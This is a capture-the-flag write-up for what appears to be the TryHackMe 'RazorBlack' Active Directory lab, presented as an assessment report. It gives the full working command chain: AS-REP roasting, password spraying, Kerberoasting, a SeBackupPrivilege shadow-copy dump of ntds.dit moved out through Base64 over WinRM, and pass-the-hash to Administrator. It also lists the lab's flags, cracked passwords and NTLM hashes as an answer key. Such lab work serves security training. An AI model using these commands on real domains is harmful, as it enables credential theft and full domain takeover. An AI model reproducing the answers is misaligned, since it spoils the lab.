![RazorBlack Banner](https://raw.githubusercontent.com/vetementsvmnts/Active-Directory-Security-Operations/main/Offensive/RazorBlack/Assets/RazorBlackBanner.png)

# Active Directory Security Assessment — RazorBlack (HAVEN-DC)

**Domain:** `raz0rblack.thm`
**Domain Controller:** `HAVEN-DC` (`DC=raz0rblack,DC=thm`)
**Objective:** Assess Active Directory attack surface, validate credential exposure, and demonstrate domain compromise path.
**Classification:** Public Portfolio / Sanitized Technical Report

---

## Executive Summary

The assessment identified multiple compounding misconfigurations across identity, file-sharing, and privilege controls that allowed full Domain Controller compromise from an unauthenticated starting position:

1. Anonymous/Everyone NFS export exposing employee data.
2. Kerberos account without pre-authentication (`AS-REP Roasting`).
3. Password reuse and expired-account handling abuse (`SAMR`).
4. Sensitive backup archive (`ntds.dit` + `SYSTEM`) stored on an SMB share.
5. Kerberoastable service account with weak password.
6. Excessive privilege (`SeBackupPrivilege`) and WinRM access.
7. Pass-the-Hash (PtH) authentication using extracted NTLM hashes.

---

## 1. Reconnaissance & Enumeration

| Service | Port | Finding |
|---|---|---|
| LDAP | 389 | RootDSE exposed; domain naming context `DC=raz0rblack,DC=thm` |
| NFS | 2049 | Export `/users` accessible by `everyone` |
| Kerberos | 88 | KDC available for username enumeration/roasting |
| SMB | 445 | Signing enabled; shares include `trash` |
| WinRM | 5985 | HTTP WinRM enabled |

![Nmap full scan](https://raw.githubusercontent.com/vetementsvmnts/Active-Directory-Security-Operations/main/Offensive/RazorBlack/Assets/Nmap-Scan.png)

```bash
mkdir -p ~/razorblack ~/razorblack-evidence/Screenshots
cd ~/razorblack
export TARGET_IP=10.130.190.231

# Connectivity check
ping -c 3 $TARGET_IP

# Full Nmap scan
sudo nmap -sC -sV -p- $TARGET_IP -oN ~/razorblack/nmap-full.txt

# LDAP rootDSE -> Domain Name
ldapsearch -x -H ldap://$TARGET_IP -s base namingContexts | tee ~/razorblack/01-ldap-domain.txt
```

**Q: What is the Domain Name?**

![Domain Name answer](https://raw.githubusercontent.com/vetementsvmnts/Active-Directory-Security-Operations/main/Offensive/RazorBlack/Assets/Domain-Name.png)

**Answer:** `raz0rblack.thm`

---

## 2. NFS Enumeration — Steven's Flag

```bash
showmount -e $TARGET_IP | tee ~/razorblack/02-showmount.txt

sudo umount /mnt/users 2>/dev/null
sudo mkdir -p /mnt/users
sudo mount -t nfs $TARGET_IP:/users /mnt/users -o nolock

sudo ls -la /mnt/users | tee ~/razorblack/03-nfs-files.txt
sudo cat /mnt/users/sbradley.txt | tee ~/razorblack/04-steven-flag.txt

sudo cp /mnt/users/employee_status.xlsx ~/razorblack/
sudo chown $USER:$USER ~/razorblack/employee_status.xlsx
```

![NFS user.txt listing](https://raw.githubusercontent.com/vetementsvmnts/Active-Directory-Security-Operations/main/Offensive/RazorBlack/Assets/User.txt.png)

**Q: What is Steven's Flag?**

![Steven's Flag answer](https://raw.githubusercontent.com/vetementsvmnts/Active-Directory-Security-Operations/main/Offensive/RazorBlack/Assets/Steven%20Flag.png)

**Answer:** `THM{ab53e05c9a98def00314a14ccbfa8104}`

### Username list (from spreadsheet, format: first-initial + lastname)

```bash
cat > ~/razorblack/user.txt << 'EOF'
dport
iroyce
tvidal
aedwards
cingram
ncassidy
rzaydan
lvetrova
rdelgado
twilliams
sbradley
clin
EOF
cat ~/razorblack/user.txt
```

---

## 3. AS-REP Roasting (`twilliams`)

```bash
cd ~/razorblack
impacket-GetNPUsers raz0rblack.thm/ -dc-ip $TARGET_IP \
  -usersfile user.txt -no-pass -format hashcat \
  -outputfile asrep_hashes.txt

cat asrep_hashes.txt

john --format=krb5asrep --wordlist=/usr/share/wordlists/rockyou.txt \
  asrep_hashes.txt | tee ~/razorblack/09-asrep-crack.txt

john --format=krb5asrep --show asrep_hashes.txt | tee ~/razorblack/10-asrep-cracked-show.txt
```

**Result:** `twilliams : roastpotatoes`

---

## 4. Password Spray & `sbradley` Password Reset

```bash
kerbrute passwordspray --dc $TARGET_IP -d raz0rblack.thm \
  user.txt roastpotatoes | tee ~/razorblack/11-passwordspray.txt

impacket-changepasswd raz0rblack.thm/sbradley:roastpotatoes@$TARGET_IP \
  -newpass 'Password123!' -protocol smb-samr | tee ~/razorblack/12-sbradley-changepasswd.txt

crackmapexec smb $TARGET_IP -u sbradley -p 'Password123!' \
  --shares | tee ~/razorblack/13-sbradley-shares.txt
```

**Result:** `sbradley` password reset to `Password123!`; `trash` share shows `READ`

---

## 5. SMB `trash` Share & Zip Password

```bash
cd ~/razorblack
rm -f experiment_gone_wrong.zip chat_log_20210222143423.txt sbradley.txt

smbclient //$TARGET_IP/trash -U 'sbradley%Password123!'
```

Inside `smb: \>`:

```text
prompt off
mget *
exit
```

![SMB client mget session](https://raw.githubusercontent.com/vetementsvmnts/Active-Directory-Security-Operations/main/Offensive/RazorBlack/Assets/ZipSmbClient.png)

```bash
ls -lh ~/razorblack/experiment_gone_wrong.zip ~/razorblack/chat_log_20210222143423.txt ~/razorblack/sbradley.txt

cd ~/razorblack
zip2john experiment_gone_wrong.zip > ziphash.txt

john --wordlist=/usr/share/wordlists/rockyou.txt ziphash.txt \
  | tee ~/razorblack/16-zip-crack.txt

john --show ziphash.txt | tee ~/razorblack/17-zip-cracked-show.txt
```

![Zip password crack](https://raw.githubusercontent.com/vetementsvmnts/Active-Directory-Security-Operations/main/Offensive/RazorBlack/Assets/ZipPassword.png)

```bash
# Fresh-crack proof using a separate pot file
john --pot=~/razorblack/zip_fresh.pot --wordlist=/usr/share/wordlists/rockyou.txt \
  ziphash.txt | tee ~/razorblack/16-zip-crack-fresh.txt
```

![Zip password confirmation](https://raw.githubusercontent.com/vetementsvmnts/Active-Directory-Security-Operations/main/Offensive/RazorBlack/Assets/ZipPass2.png)

```bash
cat chat_log_20210222143423.txt | tee ~/razorblack/18-chat-log.txt

# Extract the zip (password: electromagnetismo)
unzip -o experiment_gone_wrong.zip
ls -lh ntds.dit system.hive | tee ~/razorblack/17-zip-extracted.txt
```

**Q: What is the zip file's password?**

![Zip password answer](https://raw.githubusercontent.com/vetementsvmnts/Active-Directory-Security-Operations/main/Offensive/RazorBlack/Assets/Zip-Password.png)

**Answer:** `electromagnetismo`

---

## 6. Kerberoasting (`xyan1d3`)

```bash
cd ~/razorblack
impacket-GetUserSPNs raz0rblack.thm/twilliams:roastpotatoes \
  -dc-ip $TARGET_IP -request \
  -outputfile kerberoast_hashes.txt | tee ~/razorblack/24-kerberoast.txt

cat kerberoast_hashes.txt

john --format=krb5tgs --wordlist=/usr/share/wordlists/rockyou.txt \
  kerberoast_hashes.txt | tee ~/razorblack/25-kerberoast-crack.txt

john --format=krb5tgs --show kerberoast_hashes.txt \
  | tee ~/razorblack/26-kerberoast-show.txt
```

**Q: What is Xyan1d3's password?**

![Kerberoast crack](https://raw.githubusercontent.com/vetementsvmnts/Active-Directory-Security-Operations/main/Offensive/RazorBlack/Assets/HashCrack.png)

**Result:** `xyan1d3 : cyanide9amine5628`

---

## 7. Live NTDS Dump via `SeBackupPrivilege`

### Connect as `xyan1d3` and confirm privilege

```powershell
evil-winrm -i $TARGET_IP -u xyan1d3 -p cyanide9amine5628
```

```powershell
whoami /priv
```

### Create volume shadow copy with `diskshadow`

```powershell
mkdir C:\temp

"set metadata C:\temp\metadata.cab" | Out-File -Encoding ascii C:\temp\shadow.txt
"set context persistent nowriters"   | Out-File -Encoding ascii -Append C:\temp\shadow.txt
"add volume c: alias mydrive"       | Out-File -Encoding ascii -Append C:\temp\shadow.txt
"create"                            | Out-File -Encoding ascii -Append C:\temp\shadow.txt
"expose %mydrive% z:"                | Out-File -Encoding ascii -Append C:\temp\shadow.txt

type C:\temp\shadow.txt
diskshadow /s C:\temp\shadow.txt

dir Z:\
```

### Copy live files using backup mode

```powershell
robocopy /b Z:\windows\ntds C:\temp ntds.dit
robocopy /b Z:\windows\system32\config C:\temp SYSTEM
dir C:\temp
```

### Transfer the live files using `script` + gzip/Base64 (Evil-WinRM `download` fails with `EstandardError`)

```bash
# On Kali
exit   # close current Evil-WinRM
cd ~/razorblack
script -q -c "evil-winrm -i $TARGET_IP -u xyan1d3 -p cyanide9amine5628" \
  ~/razorblack/evil_session.log
```

First `ntds.dit`:

```powershell
$ms = New-Object System.IO.MemoryStream; $gz = New-Object System.IO.Compression.GZipStream -ArgumentList $ms, ([System.IO.Compression.CompressionMode]::Compress); $b = [IO.File]::ReadAllBytes("C:\temp\ntds.dit"); $gz.Write($b,0,$b.Length); $gz.Close(); $b64 = [Convert]::ToBase64String($ms.ToArray()); Write-Output "===BEGIN_NTDS==="; for($i=0; $i -lt $b64.Length; $i+=4096){ Write-Output $b64.Substring($i, [Math]::Min(4096, $b64.Length-$i)) }; Write-Output "===END_NTDS==="
```

Then `SYSTEM`:

```powershell
$ms = New-Object System.IO.MemoryStream; $gz = New-Object System.IO.Compression.GZipStream -ArgumentList $ms, ([System.IO.Compression.CompressionMode]::Compress); $b = [IO.File]::ReadAllBytes("C:\temp\SYSTEM"); $gz.Write($b,0,$b.Length); $gz.Close(); $b64 = [Convert]::ToBase64String($ms.ToArray()); Write-Output "===BEGIN_SYSTEM==="; for($i=0; $i -lt $b64.Length; $i+=4096){ Write-Output $b64.Substring($i, [Math]::Min(4096, $b64.Length-$i)) }; Write-Output "===END_SYSTEM==="
```

```powershell
exit
```

### Decode the log back into files (on Kali)

```bash
cd ~/razorblack
python3 - <<'EOF'
import re, base64, gzip
log = open('evil_session.log','rb').read().decode('utf-8','ignore')
log = re.sub(r'\x1b\[[0-9;?]*[A-Za-z]', '', log).replace('\r','')
lines = log.splitlines()

def extract(tag):
    b = f'===BEGIN_{tag}==='
    e = f'===END_{tag}==='
    try:
        si = next(i for i,l in enumerate(lines) if l.strip()==b)
        ei = next(i for i,l in enumerate(lines[si+1:], si+1) if l.strip()==e)
    except StopIteration:
        print('Markers not found for', tag); return None
    block = ''.join(l.strip() for l in lines[si+1:ei])
    b64 = re.sub(r'[^A-Za-z0-9+/=]', '', block)
    return gzip.decompress(base64.b64decode(b64))

ntds = extract('NTDS')
if ntds:
    open('live-ntds.dit','wb').write(ntds)
    print('live-ntds.dit written:', len(ntds), 'bytes')

sys = extract('SYSTEM')
if sys:
    open('live-SYSTEM','wb').write(sys)
    print('live-SYSTEM written:', len(sys), 'bytes')
EOF

ls -lh ~/razorblack/live-ntds.dit ~/razorblack/live-SYSTEM
```

### Dump hashes from the live files

```bash
cd ~/razorblack
impacket-secretsdump -ntds live-ntds.dit -system live-SYSTEM LOCAL \
  | tee ~/razorblack/27-live-ntds-dump.txt

grep -i "lvetrova" ~/razorblack/27-live-ntds-dump.txt \
  | tee ~/razorblack/29-lvetrova-hash.txt

grep -i "Administrator:500" ~/razorblack/27-live-ntds-dump.txt \
  | tee ~/razorblack/30-live-admin-hash.txt
```

![Live NTDS dump output](https://raw.githubusercontent.com/vetementsvmnts/Active-Directory-Security-Operations/main/Offensive/RazorBlack/Assets/HashOutput.png)

![Final hash output](https://raw.githubusercontent.com/vetementsvmnts/Active-Directory-Security-Operations/main/Offensive/RazorBlack/Assets/FinalHashOutput.png)

**Q: What is Ljudmila's Hash?**

![Ljudmila's Hash answer](https://raw.githubusercontent.com/vetementsvmnts/Active-Directory-Security-Operations/main/Offensive/RazorBlack/Assets/Ljudmila's%20Hash.png)

![Ljudmila's Hash evidence 1](https://raw.githubusercontent.com/vetementsvmnts/Active-Directory-Security-Operations/main/Offensive/RazorBlack/Assets/L-Hash.png)

![Ljudmila's Hash evidence 2](https://raw.githubusercontent.com/vetementsvmnts/Active-Directory-Security-Operations/main/Offensive/RazorBlack/Assets/L-Hash2.png)

**Answer:** `f220d3988deb3f516c73f40ee16c431d`
Live Administrator hash: `9689931bed40ca5a2ce1218210177f0c`

---

## 8. Ljudmila's Flag (Pass-the-Hash)

```powershell
evil-winrm -i $TARGET_IP -u lvetrova -H f220d3988deb3f516c73f40ee16c431d
```

```powershell
cd C:\Users\lvetrova
ls
$creds = Import-Clixml -Path .\lvetrova.xml
$creds.GetNetworkCredential().password
exit
```

**Q: What is Ljudmila's Flag?**

**Answer:** `THM{694362e877adef0d85a92e6d17551fe4}`

> No dedicated evidence screenshot was identified for this specific flag in the Assets folder — add one here if you have it (e.g. a terminal capture of the `Import-Clixml` output).

Also verify the hash against the DC:

```bash
crackmapexec winrm $TARGET_IP -u lvetrova \
  -H f220d3988deb3f516c73f40ee16c431d -d raz0rblack.thm \
  | tee ~/razorblack/31-lvetrova-verify.txt
```

---

## 9. Xyan1d3's Flag

```powershell
evil-winrm -i $TARGET_IP -u xyan1d3 -p cyanide9amine5628
```

```powershell
cd C:\Users\xyan1d3
ls
$creds = Import-Clixml -Path .\xyan1d3.xml
$creds.GetNetworkCredential().password
exit
```

**Q: What is Xyan1d3's Flag?**

**Answer:** `THM{62ca7e0b901aa8f0b233cade0839b5bb}`

> No dedicated evidence screenshot was identified for this specific flag in the Assets folder — add one here if available.

---

## 10. Root Flag (Administrator Pass-the-Hash)

```powershell
evil-winrm -i $TARGET_IP -u Administrator -H 9689931bed40ca5a2ce1218210177f0c
```

```powershell
cd C:\Users\Administrator
ls
type root.xml
```

Copy the hex string from `<SS N="Password">...` and exit:

```powershell
exit
```

Decode the hex on Kali:

```bash
grep -E '^[0-9a-fA-F]+$' ~/razorblack/root_hex.txt | tr -d '\n' | xxd -r -p
# or paste directly:
echo "44616d6e20796f752061726520612067656e6975732e..." | xxd -r -p
```

**Q: What is the root Flag?**

![Root Flag answer](https://raw.githubusercontent.com/vetementsvmnts/Active-Directory-Security-Operations/main/Offensive/RazorBlack/Assets/Root-Flag.png)

**Answer:** `THM{1b4f46cc4fba46348273d18dc91da20d}`

---

## 11. Tyson's Flag

Still as Administrator (or reconnect with the same hash):

```powershell
cd C:\Users\twilliams
ls
type .\definitely_*
exit
```

**Q: What is Tyson's Flag?**

![Tyson's Flag answer](https://raw.githubusercontent.com/vetementsvmnts/Active-Directory-Security-Operations/main/Offensive/RazorBlack/Assets/Tyson's-flag.png)

**Answer:** `THM{5144f2c4107b7cab04916724e3749fb0}`

---

## 12. Top Secret & Cookie

### Top secret

```powershell
where.exe /R C:\ *top*secret*
# -> C:\Program Files\Top Secret\top_secret.png

download "C:\Program Files\Top Secret\top_secret.png" /home/vetementsvmnts/top_secret.png
exit
```

On Kali:

```bash
xdg-open ~/top_secret.png
```

The image shows the Vim exit command.

**Q: What is the complete top secret?**

**Answer:** `:wq`

### Cookie

```powershell
cat C:\Users\Administrator\cookie.json
exit
```

Decode Base64:

```bash
echo "TG9vayB0aGlzIGlzIHlvdXIgY29va2llLgpGdW5GYWN0IDogVGhpcyBjb29raWUgY2FuIGNoYW5nZSBpdHMgb3duIGZsYXZvdXIgYXV0b21hdGljYWxseS4gVG8gdGVzdCBpdCBqdXN0IHRoaW5rIG9mIHlvdXIgZmF2b3VyaXRlIGZsYXZvdXIuCgpBbmQgc3RvcCBwdXR0aW5nICdPUiAnMSc9JzEgaW5zaWRlIGxvZ2luLnBocAoKRW5qb3kgeW91ciBDb29raWU=" | base64 -d
```

**Q: Did you like your cookie?**

**Answer:** `Yes`

> No dedicated evidence screenshots were identified for the "top secret" or "cookie" questions in the Assets folder. `Screenshot 2026-12-29 194705.png` is included below as general supporting evidence from this phase — move or rename it if it belongs to a specific question.

![Supporting evidence](https://raw.githubusercontent.com/vetementsvmnts/Active-Directory-Security-Operations/main/Offensive/RazorBlack/Assets/Screenshot%202026-12-29%20194705.png)

---

## 13. Evidence Packaging & Room Completion

```bash
mkdir -p ~/razorblack-evidence/{Screenshots,text}

cd ~/razorblack
john --format=krb5asrep --show asrep_hashes.txt > ~/razorblack-evidence/text/asrep-cracked.txt
john --format=krb5tgs --show kerberoast_hashes.txt > ~/razorblack-evidence/text/kerberoast-cracked.txt
john --show ziphash.txt | head -3 > ~/razorblack-evidence/text/zip-cracked.txt
grep -i "lvetrova" 27-live-ntds-dump.txt > ~/razorblack-evidence/text/lvetrova-hash.txt
grep -i "Administrator:500" 27-live-ntds-dump.txt > ~/razorblack-evidence/text/admin-hash.txt
cat chat_log_20210222143423.txt > ~/razorblack-evidence/text/chat-log.txt
```

Push the structure to the repo:

```bash
# Copy evidence into your cloned repo folder and commit
cp -r ~/razorblack-evidence/* /path/to/Active-Directory-Security-Operations/Offensive/RazorBlack/
cd /path/to/Active-Directory-Security-Operations
git add .
git commit -m "docs(assessments): add RazorBlack AD attack chain and detection coverage"
git push
```

![Room completion](https://raw.githubusercontent.com/vetementsvmnts/Active-Directory-Security-Operations/main/Offensive/RazorBlack/Assets/RazorBlack-RoomCompletion.png)

---

## Final Answer Summary

| Question | Answer | Evidence file |
|---|---|---|
| Domain Name | `raz0rblack.thm` | `Domain-Name.png` |
| Steven's Flag | `THM{ab53e05c9a98def00314a14ccbfa8104}` | `Steven Flag.png` |
| Zip file's password | `electromagnetismo` | `Zip-Password.png` |
| Ljudmila's Hash | `f220d3988deb3f516c73f40ee16c431d` | `Ljudmila's Hash.png` |
| Ljudmila's Flag | `THM{694362e877adef0d85a92e6d17551fe4}` | *(not yet captured)* |
| Xyan1d3's password | `cyanide9amine5628` | `HashCrack.png` |
| Xyan1d3's Flag | `THM{62ca7e0b901aa8f0b233cade0839b5bb}` | *(not yet captured)* |
| Root Flag | `THM{1b4f46cc4fba46348273d18dc91da20d}` | `Root-Flag.png` |
| Tyson's Flag | `THM{5144f2c4107b7cab04916724e3749fb0}` | `Tyson's-flag.png` |
| Complete top secret | `:wq` | *(not yet captured)* |
| Cookie | `Yes` | *(not yet captured)* |

---

## Key Lessons / Gotchas Encountered

| Issue | Fix |
|---|---|
| `smbpasswd` disconnects on expired password | Use `impacket-changepasswd ... -protocol smb-samr` |
| `diskshadow` fails: "`.cab` cannot be stored in read-only dir" | Add `set metadata C:\temp\metadata.cab` as first line |
| `robocopy ERROR 3` | Shadow copy failed -> fix `diskshadow` script first |
| Evil-WinRM `download` fails with `EstandardError` | Use `script` + gzip/Base64 or SMB push |
| `ntds.dit` from zip has no custom users | Dump **live** `ntds.dit` via `SeBackupPrivilege` |
| `Host seems down` on Nmap | Machine expired -> restart in THM panel; new IP |
| `john` says "No hashes left to crack" | Already in pot file -> use `--show` |
| `Import-Clixml root.xml` fails | Root XML is plain hex, not encrypted -> `cat` + `xxd -r -p` |
